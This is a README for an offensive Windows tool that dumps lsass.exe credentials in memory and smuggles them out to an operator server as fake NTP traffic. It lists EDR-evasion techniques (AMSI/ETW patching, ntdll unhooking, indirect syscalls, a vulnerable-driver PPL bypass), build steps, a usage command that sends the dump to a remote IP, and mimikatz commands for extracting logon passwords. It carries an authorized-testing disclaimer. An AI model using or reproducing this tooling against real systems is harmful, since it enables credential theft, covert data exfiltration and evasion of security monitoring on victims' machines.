<p align="center">
  <img src="assets/morpheus.jpg" alt="Morpheus" width="700"/>
</p>

<p align="center">
  <img src="https://img.shields.io/badge/language-C-brightgreen?style=flat-square" alt="Language"/>
  <img src="https://img.shields.io/badge/version-2.0-green?style=flat-square" alt="Version"/>
  <img src="https://img.shields.io/badge/license-MIT-yellow?style=flat-square" alt="License"/>
</p>

<p align="center">
  <b>In-memory credential dump &amp; NTP covert channel exfiltration.</b><br>
  <sub>FOR AUTHORIZED SECURITY TESTING ONLY.</sub>
</p>

---

## Overview

Morpheus dumps `lsass.exe` memory entirely in RAM (zero disk artifacts) and exfiltrates the compressed, encrypted dump over UDP/123 disguised as legitimate NTP traffic. Designed for red team engagements where traditional tools are detected or blocked.

**Key properties:**
- Zero file on disk -- dump captured via in-memory callback, never touches the filesystem
- NTP covert channel -- passes DPI, IDS, and firewall inspection as normal time synchronization
- EDR-aware -- indirect syscalls, ntdll unhooking, ETW/AMSI patching, sleep encryption
- RFC-compliant -- NTPv4 timestamps, extension fields, NTS-KE cookies (RFC 8915)
- FEC + retransmission -- survives packet loss over unreliable links

## Architecture

```
 [Target Host]                          [Operator Server]
 morpheus.exe                           server.py / server.ps1
      |                                       |
      | 1. Enable SeDebugPrivilege            |
      | 2. Open lsass (indirect syscall)      |
      | 3. MiniDumpWriteDump -> RAM buffer    |
      | 4. zlib compress                      |
      | 5. ChaCha20 encrypt + FEC encode      |
      |                                       |
      |---- NTP packets (UDP/123) ----------->|
      |     (data in fractional-second fields) |
      |                                       |
      |<---- Retransmit feedback (UDP/124) ---|
      |                                       |
      | 6. Sleep-encrypt buffer between sends |
      '---------------------------------------'
```

## Features

### Covert Channel
- **NTPv4 DPI evasion**: realistic epoch timestamps, sequence obfuscation, decoy packets, cover traffic to real NTP servers
- **Extension fields**: NTS Authenticator + Unique Identifier (RFC 7822), port rotation
- **ChaCha20 encryption**: 256-bit key, per-fragment nonces derived from sequence number
- **Reed-Solomon FEC**: GF(256) configurable K/M (default 16+5), handles ~10% loss
- **Retransmission**: server feedback loop on UDP/124, up to 3 cycles
- **NTS-KE**: TLS 1.3 handshake for real AEAD cookies (RFC 8915)
- **Auto-throttle**: adaptive rate limiting, configurable budget per hour
- **Pool rotation**: multiple `--dest` endpoints, round-robin with jitter

### Operational Profiles
| Profile | Base delay | Jitter | Burst | Use case |
|---------|-----------|--------|-------|----------|
| `ghost` | 2000ms | 500ms | 1 | Long-haul, minimal footprint |
| `shadow` | 200ms | 100ms | 4 | Balanced speed/stealth (default) |
| `storm` | 50ms | 20ms | 8 | Fast exfil, noisier |

### Evasion
- **Ntdll unhooking** -- clean copy from `\KnownDlls\`, overwrite hooked .text
- **Indirect syscalls** -- Hell's Gate + Halo's Gate: PEB walk, djb2 hash, SSN extraction, `jmp` to ntdll `syscall;ret` gadget
- **ETW blind** -- patch `EtwEventWrite` prologue
- **AMSI bypass** -- patch `AmsiScanBuffer`
- **String obfuscation** -- all sensitive strings XOR-encoded at compile time
- **Sleep encryption** -- XOR dump buffer during inter-packet sleeps
- **EDR thread suspension** -- freeze known EDR threads during dump window
- **Callstack spoofing** -- threadpool or timer queue callback (randomized)
- **PPID spoofing** -- optional relaunch as child of explorer.exe
- **Early cascade** -- re-unhook from fresh suspended thread
- **Telemetry flood** -- burst benign API calls before sensitive ops
- **Memory hygiene** -- RW->RX stubs, zero RWX pages
- **BYOVD** -- RTCore64.sys for PPL bypass on protected targets

### Anti-RE
- Multi-layer anti-debug (IsDebuggerPresent, NtQueryInformationProcess, PEB flags, hardware breakpoints, timing)
- Thread hiding via NtSetInformationThread
- Opaque predicates, junk functions, decoy strings

## Build

**Requirements**: `x86_64-w64-mingw32-gcc`, `libz-mingw-w64-dev`

```bash
# Debian/Ubuntu
apt install gcc-mingw-w64-x86-64 libz-mingw-w64-dev

make
```

## Usage

### Client

```
morpheus.exe <server_ip> <port> <key> [profile] [options]

Options:
  --driver <path>   RTCore64.sys path for PPL bypass
  --no-byovd        Skip PPL bypass
  --no-nts          Skip NTS-KE handshake
  --dest <ip:port>  Additional destination (repeatable)
  --budget <N>      Packets/hour cap (0 = unlimited)
  --spoof-ppid      Relaunch with spoofed parent process
```

```bash
# Generate key
openssl rand -hex 32

# Run
morpheus.exe 10.0.0.5 123 <64-hex-key> shadow
```

### Server

```bash
# Python
python3 server.py

# PowerShell
.\server.ps1
```

Output: `dump_memory.bin`

### Post-processing

```
mimikatz # sekurlsa::minidump dump_memory.bin
mimikatz # sekurlsa::logonpasswords
```

## Files

| File | Description |
|------|-------------|
| `morpheus.c` | Client -- dump, encrypt, exfiltrate |
| `byovd.h` | BYOVD PPL bypass (RTCore64.sys) |
| `server.py` | Python receiver + NTS-KE server |
| `server.ps1` | PowerShell receiver |
| `Makefile` | Cross-compile from Linux |

## Legal

**This tool is provided for authorized penetration testing and security research only.** Unauthorized access to computer systems is illegal. The authors assume no liability for misuse. Always obtain written authorization before testing.
